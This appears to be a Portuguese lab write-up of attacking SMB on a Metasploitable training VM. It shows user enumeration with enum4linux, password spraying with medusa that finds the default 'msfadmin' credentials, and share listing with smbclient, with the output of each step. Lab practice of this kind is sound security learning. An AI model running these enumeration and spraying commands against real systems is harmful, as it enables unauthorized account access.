# SMB — Enumeração + Password Spraying (Ambiente Corporativo Mal Configurado)

## 1. Enumeração de usuários

```bash
enum4linux -U 192.168.56.101 | tee enum4_output.txt
```

```
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none
[+] Got domain/workgroup name: WORKGROUP
[+] Server 192.168.56.101 allows sessions using username '', password ''
```

Lista de usuários (trecho): `games`, `nobody`, `bind`, `proxy`, `syslog`, `user`, `www-data`, `root`, `news`, `postgres`, `bin`, `mail`, `distccd`, `proftpd`, `dhcp`, `daemon`...

![enum4linux pt1](enum4%20pt1.png)

...continuação: `telnetd`, `sys`, `klog`, `postfix`, `service`, `irc`, `ftp`, `tomcat55`, `sync`, `uucp`.

![enum4linux pt2](enum4%20pt2.png)

## 2. Password spraying

1 senha testada contra vários usuários — evita bloqueio de conta por excesso de tentativas no mesmo login.

```bash
medusa -h 192.168.56.101 -U users.txt -p "msfadmin" -M smbnt -t 2 -T 50 | tee smb_spray.txt
```

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

![medusa spray](medusa.png)

## 3. Validação do acesso

```bash
smbclient -L //192.168.56.101 -U msfadmin%msfadmin
```

```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin        Disk      Home Directories

Workgroup       Master
---------       -------
WORKGROUP       METASPLOITABLE
```

![acesso validado](acesso.png)
